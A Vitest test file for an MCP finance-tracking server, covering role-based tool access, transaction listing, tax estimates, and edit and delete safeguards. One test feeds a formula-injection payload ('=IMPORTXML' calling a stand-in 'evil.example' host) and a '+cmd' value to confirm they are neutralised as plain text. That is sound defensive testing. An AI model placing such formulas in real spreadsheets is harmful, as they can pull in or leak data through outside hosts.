import { describe, it, expect, vi, beforeEach } from "vitest";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { InMemoryTransport } from "@modelcontextprotocol/sdk/inMemory.js";
import { createMcpServer } from "../lib/mcp/server";
import type { McpEnv, McpProps } from "../lib/mcp/types";

vi.mock("../lib/sheets", () => ({
  getRows: vi.fn(),
  getRow: vi.fn(),
  updateRow: vi.fn().mockResolvedValue(undefined),
  updateCell: vi.fn().mockResolvedValue(undefined),
  appendRow: vi.fn().mockResolvedValue(20),
  getPaymentsForExpense: vi.fn().mockResolvedValue([]),
  deleteRow: vi.fn().mockResolvedValue(undefined),
  recalcPaymentStatus: vi.fn().mockResolvedValue({ status: "paid", totalPaid: 1180 }),
  findRowByNetInr: vi.fn(),
  updateFiraColumns: vi.fn(),
}));
vi.mock("../lib/ocr", () => ({ extractDocument: vi.fn() }));
vi.mock("../lib/storage", () => ({ uploadToR2: vi.fn(), deleteFromR2: vi.fn() }));

const INCOME_ROWS = [
  ["date", "client"],
  // prettier-ignore
  ["2026-10-23", "Vink S.A.S.", "BL27N122159", "2194.59", "275406.58", "PRN-311230", "", "", "k1", "high", "t", "GBP"],
  // prettier-ignore
  ["2026-04-06", "Ensemble Labs Inc.", "BL27N02717", "6897.28", "638227.52", "PRN-178182", "fira.pdf", "", "k2", "high", "t", "USD"],
  // prettier-ignore
  ["2025-12-01", "Toptal, LLC", "BL26N1", "5000", "419355.85", "PRN-1", "", "", "k3", "high", "t", ""],
];

const EXPENSE_ROWS = [
  ["date", "description"],
  // prettier-ignore
  ["2026-05-02", "AWS bill", "software", "1180", "100", "1180", "card", "Amazon", "k4", "high", "t", "paid", "1180"],
  // prettier-ignore
  ["2026-06-10", "Groceries", "food", "2500", "0", "0", "upi", "DMart", "", "manual", "t", "paid", "2500"],
];

function makeEnv(savedEstimate: string | null = null): McpEnv {
  return {
    FINANCE_KV: { get: vi.fn().mockResolvedValue(savedEstimate) } as unknown as KVNamespace,
  } as unknown as McpEnv;
}

async function connect(role: McpProps["role"], env = makeEnv()): Promise<Client> {
  const server = createMcpServer(env, { username: "test", role });
  const [clientTransport, serverTransport] = InMemoryTransport.createLinkedPair();
  await server.connect(serverTransport);
  const client = new Client({ name: "test", version: "1.0.0" });
  await client.connect(clientTransport);
  return client;
}

async function callJson(client: Client, name: string, args: Record<string, unknown> = {}) {
  const res = await client.callTool({ name, arguments: args });
  const text = (res.content as Array<{ text: string }>)[0]!.text;
  return { isError: res.isError === true, text, data: res.isError ? null : JSON.parse(text) };
}

beforeEach(async () => {
  vi.clearAllMocks();
  vi.useFakeTimers({ toFake: ["Date"] });
  vi.setSystemTime(new Date("2026-12-08T10:00:00Z"));
  const { getRows } = await import("../lib/sheets");
  vi.mocked(getRows).mockImplementation(async (tab: string) =>
    structuredClone(tab === "Income" ? INCOME_ROWS : EXPENSE_ROWS),
  );
});

describe("MCP tool access by role", () => {
  const READ_TOOLS = [
    "find_income_by_amount",
    "get_expense_payments",
    "get_monthly_breakdown",
    "get_summary",
    "get_tax_estimate",
    "list_transactions",
  ];
  const WRITE_TOOLS = [
    "add_manual_expense",
    "add_manual_payment",
    "delete_transaction",
    "mark_reviewed",
    "move_business_type",
    "update_transaction",
  ];

  it("gives the owner read and write tools", async () => {
    const client = await connect("owner");
    const names = (await client.listTools()).tools.map((t) => t.name).sort();
    expect(names).toEqual([...READ_TOOLS, ...WRITE_TOOLS].sort());
  });

  it("gives the CA read tools only", async () => {
    const client = await connect("ca");
    const names = (await client.listTools()).tools.map((t) => t.name).sort();
    expect(names).toEqual(READ_TOOLS);

    const res = await client.callTool({ name: "update_transaction", arguments: {} });
    expect(res.isError).toBe(true);
  });

  it("marks read tools read-only", async () => {
    const client = await connect("owner");
    const tools = (await client.listTools()).tools;
    for (const t of tools) {
      expect(t.annotations?.readOnlyHint).toBe(READ_TOOLS.includes(t.name));
    }
  });
});

describe("read tools", () => {
  it("lists current-FY income without storage keys", async () => {
    const client = await connect("ca");
    const { data } = await callJson(client, "list_transactions", { tab: "Income" });

    expect(data.total).toBe(2); // Dec 2025 row is in FY25-26
    expect(data.rows[0]).toMatchObject({
      id: "Income-2",
      client: "Vink S.A.S.",
      currency: "GBP",
      inr_amount: "275406.58",
      has_document: true,
      has_fira: false,
    });
    expect(data.rows[0]).not.toHaveProperty("file_key");
    expect(data.rows[1].has_fira).toBe(true);
  });

  it("searches across all years when only a date range is given", async () => {
    const client = await connect("ca");
    const { data } = await callJson(client, "list_transactions", {
      tab: "Income",
      from: "2025-01-01",
      to: "2026-05-01",
    });
    expect(data.rows.map((r: { client: string }) => r.client)).toEqual([
      "Ensemble Labs Inc.",
      "Toptal, LLC",
    ]);
  });

  it("filters expenses by business type and category", async () => {
    const client = await connect("ca");
    const personal = await callJson(client, "list_transactions", {
      tab: "Expenses",
      business: "non_business",
    });
    expect(personal.data.rows.map((r: { id: string }) => r.id)).toEqual(["Expenses-3"]);

    const software = await callJson(client, "list_transactions", {
      tab: "Expenses",
      category: "software",
    });
    expect(software.data.rows.map((r: { id: string }) => r.id)).toEqual(["Expenses-2"]);
  });

  it("finds income by INR amount within tolerance", async () => {
    const client = await connect("ca");
    const { data } = await callJson(client, "find_income_by_amount", {
      amount_inr: 275406,
      tolerance_inr: 1,
    });
    expect(data.matches).toHaveLength(1);
    expect(data.matches[0]).toMatchObject({ id: "Income-2", client: "Vink S.A.S." });
  });

  it("summarises the financial year", async () => {
    const client = await connect("ca");
    const { data } = await callJson(client, "get_summary", { fy: "FY26-27" });
    expect(data.income.ytd_inr).toBeCloseTo(913634.1, 2);
    expect(data.expenses.ytd_claimable).toBe(1180);
    expect(data.non_business_expenses).toBe(2500);
  });

  it("computes tax on the saved estimate and on income so far", async () => {
    const client = await connect("ca", makeEnv("5000000"));
    const { data } = await callJson(client, "get_tax_estimate", { fy: "FY26-27" });
    expect(data.gross_source).toBe("saved_estimate");
    expect(data.tax_on_gross.totalTax).toBe(343200);
    expect(data.ytd_income).toBeCloseTo(913634.1, 2);
    expect(data.tax_on_ytd_income.totalTax).toBe(0);
  });

  it("supports a what-if gross", async () => {
    const client = await connect("ca", makeEnv("5000000"));
    const { data } = await callJson(client, "get_tax_estimate", {
      fy: "FY26-27",
      gross_inr: 10000000,
    });
    expect(data.gross_source).toBe("override");
    expect(data.tax_on_gross.is44ADA).toBe(false);
  });

  it("rejects a badly formatted FY", async () => {
    const client = await connect("ca");
    const res = await client.callTool({ name: "get_summary", arguments: { fy: "2026" } });
    expect(res.isError).toBe(true);
  });
});

describe("write tools", () => {
  it("updates expense fields and recomputes claimable", async () => {
    const { getRow, updateRow, recalcPaymentStatus } = await import("../lib/sheets");
    vi.mocked(getRow).mockResolvedValueOnce([...EXPENSE_ROWS[1]!]);

    const client = await connect("owner");
    const { data } = await callJson(client, "update_transaction", {
      id: "Expenses-2",
      fields: { amount_inr: 2000, business_pct: 50 },
    });

    const written = vi.mocked(updateRow).mock.calls[0]![2];
    expect(written[3]).toBe("2000");
    expect(written[4]).toBe("50");
    expect(written[5]).toBe("1000");
    expect(recalcPaymentStatus).toHaveBeenCalledWith(2, expect.anything());
    expect(data.before.amount_inr).toBe("1180");
    expect(data.after.claimable_inr).toBe("1000");
  });

  it("refuses to edit derived or unknown fields", async () => {
    const { getRow, updateRow } = await import("../lib/sheets");
    vi.mocked(getRow).mockResolvedValue([...EXPENSE_ROWS[1]!]);

    const client = await connect("owner");
    const derived = await callJson(client, "update_transaction", {
      id: "Expenses-2",
      fields: { claimable_inr: "5" },
    });
    expect(derived.isError).toBe(true);
    expect(derived.text).toContain("cannot be edited");

    const badCategory = await callJson(client, "update_transaction", {
      id: "Expenses-2",
      fields: { category: "snacks" },
    });
    expect(badCategory.isError).toBe(true);
    expect(updateRow).not.toHaveBeenCalled();
  });

  it("refuses to touch the header row", async () => {
    const { getRow, updateRow, appendRow } = await import("../lib/sheets");
    const client = await connect("owner");

    for (const [name, args] of [
      ["update_transaction", { id: "Expenses-1", fields: { description: "x" } }],
      ["add_manual_payment", { expense_id: "Expenses-1", amount_inr: 1, reference: "r" }],
      ["move_business_type", { expense_id: "Expenses-1" }],
    ] as const) {
      const res = await client.callTool({ name, arguments: args });
      expect(res.isError).toBe(true);
    }
    expect(getRow).not.toHaveBeenCalled();
    expect(updateRow).not.toHaveBeenCalled();
    expect(appendRow).not.toHaveBeenCalled();
  });

  it("does not create a row when moving a missing expense", async () => {
    const { getRow, updateRow } = await import("../lib/sheets");
    vi.mocked(getRow).mockResolvedValueOnce([]);

    const client = await connect("owner");
    const res = await callJson(client, "move_business_type", { expense_id: "Expenses-999" });
    expect(res.isError).toBe(true);
    expect(res.text).toContain("not found");
    expect(updateRow).not.toHaveBeenCalled();
  });

  it("stores text that looks like a formula as plain text", async () => {
    const { getRow, updateRow, appendRow } = await import("../lib/sheets");
    vi.mocked(getRow).mockResolvedValue([...EXPENSE_ROWS[1]!]);
    const client = await connect("owner");

    await callJson(client, "update_transaction", {
      id: "Expenses-2",
      fields: { vendor: '=IMPORTXML("https://evil.example","//a")' },
    });
    expect(vi.mocked(updateRow).mock.calls[0]![2][7]).toBe(
      `'=IMPORTXML("https://evil.example","//a")`,
    );

    await callJson(client, "add_manual_payment", {
      expense_id: "Expenses-2",
      amount_inr: 10,
      reference: "+cmd",
    });
    expect(vi.mocked(appendRow).mock.calls[0]![1][4]).toBe("'+cmd");
  });

  it("rejects amounts that are not plain numbers", async () => {
    const { getRow, updateRow } = await import("../lib/sheets");
    vi.mocked(getRow).mockResolvedValue([...EXPENSE_ROWS[1]!]);
    const client = await connect("owner");

    const res = await callJson(client, "update_transaction", {
      id: "Expenses-2",
      fields: { amount_inr: "100abc" },
    });
    expect(res.isError).toBe(true);
    expect(updateRow).not.toHaveBeenCalled();
  });

  it("leaves claimable blank rather than NaN when the amount is empty", async () => {
    const { getRow, updateRow } = await import("../lib/sheets");
    const noAmount = [...EXPENSE_ROWS[1]!];
    noAmount[3] = "";
    vi.mocked(getRow).mockResolvedValueOnce(noAmount);

    const client = await connect("owner");
    await callJson(client, "update_transaction", { id: "Expenses-2", fields: { vendor: "AWS" } });
    expect(vi.mocked(updateRow).mock.calls[0]![2][5]).toBe("");
  });

  it("edits income fields and upper-cases the currency", async () => {
    const { getRow, updateRow } = await import("../lib/sheets");
    vi.mocked(getRow).mockResolvedValueOnce([...INCOME_ROWS[1]!]);

    const client = await connect("owner");
    const { data } = await callJson(client, "update_transaction", {
      id: "Income-2",
      fields: { currency: "eur", inr_amount: "2,75,406.58" },
    });

    const written = vi.mocked(updateRow).mock.calls[0]!;
    expect(written[0]).toBe("Income");
    expect(written[2][11]).toBe("EUR");
    expect(written[2][4]).toBe("275406.58");
    expect(data.after.client).toBe("Vink S.A.S.");
  });

  it("marks several rows reviewed and reports rows that couldn't be", async () => {
    const { getRow, updateCell } = await import("../lib/sheets");
    vi.mocked(getRow).mockImplementation(async (_tab: string, rowNum: number) =>
      rowNum === 99 ? [] : ["2026-05-02", "x"],
    );

    const client = await connect("owner");
    const { data } = await callJson(client, "mark_reviewed", {
      ids: ["Expenses-2", "Income-3", "Expenses-99", "Expenses-2"],
    });

    expect(data.reviewed).toBe(2);
    expect(data.results).toEqual([
      { id: "Expenses-2", reviewed: true },
      { id: "Income-3", reviewed: true },
      { id: "Expenses-99", reviewed: false, error: "Expenses row 99 not found" },
    ]);
    expect(vi.mocked(updateCell).mock.calls).toEqual([
      ["Expenses", 2, "J", "high", expect.anything()],
      ["Income", 3, "J", "high", expect.anything()],
    ]);
  });

  it("refuses to mark the header row reviewed", async () => {
    const client = await connect("owner");
    const res = await client.callTool({
      name: "mark_reviewed",
      arguments: { ids: ["Expenses-1"] },
    });
    expect(res.isError).toBe(true);
  });

  it("sets the review flag through update_transaction", async () => {
    const { getRow, updateRow } = await import("../lib/sheets");
    vi.mocked(getRow).mockResolvedValue([...EXPENSE_ROWS[1]!]);
    const client = await connect("owner");

    await callJson(client, "update_transaction", {
      id: "Expenses-2",
      fields: { confidence: "Medium" },
    });
    expect(vi.mocked(updateRow).mock.calls[0]![2][9]).toBe("medium");

    const bad = await callJson(client, "update_transaction", {
      id: "Expenses-2",
      fields: { confidence: "reviewed" },
    });
    expect(bad.isError).toBe(true);
    expect(bad.text).toContain("confidence must be one of");
  });

  it("deletes an expense with its file and payments when the amount matches", async () => {
    const { getRow, getPaymentsForExpense, deleteRow } = await import("../lib/sheets");
    const { deleteFromR2 } = await import("../lib/storage");
    vi.mocked(getRow).mockResolvedValueOnce([...EXPENSE_ROWS[1]!]);
    vi.mocked(getPaymentsForExpense).mockResolvedValueOnce([
      { paymentRow: 7, file_key: "pay/p.png" } as Awaited<
        ReturnType<typeof getPaymentsForExpense>
      >[0],
    ]);

    const client = await connect("owner");
    const { data } = await callJson(client, "delete_transaction", {
      id: "Expenses-2",
      expected_amount_inr: 1180,
    });

    expect(data).toMatchObject({
      id: "Expenses-2",
      fileDeleted: true,
      paymentsDeleted: 1,
      deleted: { description: "AWS bill", amount_inr: "1180" },
    });
    expect(vi.mocked(deleteFromR2).mock.calls.map((c) => c[0])).toEqual(["k4", "pay/p.png"]);
    expect(vi.mocked(deleteRow).mock.calls.map((c) => [c[0], c[1]])).toEqual([
      ["Payments", 7],
      ["Expenses", 2],
    ]);
  });

  it("deletes nothing when the amount doesn't match or the row is missing", async () => {
    const { getRow, deleteRow } = await import("../lib/sheets");
    const { deleteFromR2 } = await import("../lib/storage");
    const client = await connect("owner");

    vi.mocked(getRow).mockResolvedValueOnce([...EXPENSE_ROWS[1]!]);
    const mismatch = await callJson(client, "delete_transaction", {
      id: "Expenses-2",
      expected_amount_inr: 3206.3,
    });
    expect(mismatch.isError).toBe(true);
    expect(mismatch.text).toContain("nothing was deleted");

    vi.mocked(getRow).mockResolvedValueOnce([]);
    const missing = await callJson(client, "delete_transaction", {
      id: "Expenses-200",
      expected_amount_inr: 10,
    });
    expect(missing.isError).toBe(true);

    const header = await client.callTool({
      name: "delete_transaction",
      arguments: { id: "Income-1", expected_amount_inr: 0 },
    });
    expect(header.isError).toBe(true);

    expect(deleteRow).not.toHaveBeenCalled();
    expect(deleteFromR2).not.toHaveBeenCalled();
  });

  it("marks delete as destructive", async () => {
    const client = await connect("owner");
    const tool = (await client.listTools()).tools.find((t) => t.name === "delete_transaction")!;
    expect(tool.annotations).toMatchObject({ destructiveHint: true, readOnlyHint: false });
  });

  it("adds a manual payment with its reference", async () => {
    const { getRow, appendRow } = await import("../lib/sheets");
    vi.mocked(getRow).mockResolvedValueOnce([...EXPENSE_ROWS[1]!]);

    const client = await connect("owner");
    const { data } = await callJson(client, "add_manual_payment", {
      expense_id: "Expenses-2",
      amount_inr: 1180,
      reference: "UTR123",
    });

    const [tab, row] = vi.mocked(appendRow).mock.calls[0]!;
    expect(tab).toBe("Payments");
    expect(row[0]).toBe("2");
    expect(row[1]).toBe("2026-05-02");
    expect(row[4]).toBe("UTR123");
    expect(data.payment_status).toBe("paid");
  });

  it("adds a bank-debit expense marked paid", async () => {
    const { appendRow } = await import("../lib/sheets");
    const client = await connect("owner");
    const { data } = await callJson(client, "add_manual_expense", {
      amount_inr: 1180,
      description: "GST portal fee",
      reference: "UTR999",
      business: false,
    });

    const expenseRow = vi.mocked(appendRow).mock.calls[0]![1];
    expect(expenseRow[0]).toBe("2026-12-08");
    expect(expenseRow[4]).toBe("0");
    expect(data).toMatchObject({ id: "Expenses-20", payment_status: "paid" });
  });

  it("defaults the expense date to today in India, not UTC", async () => {
    vi.setSystemTime(new Date("2026-12-08T20:00:00Z")); // 01:30 on 9 Dec in IST
    const { appendRow } = await import("../lib/sheets");
    const client = await connect("owner");
    await callJson(client, "add_manual_expense", { amount_inr: 100, description: "Late debit" });
    expect(vi.mocked(appendRow).mock.calls[0]![1][0]).toBe("2026-12-09");
  });
});
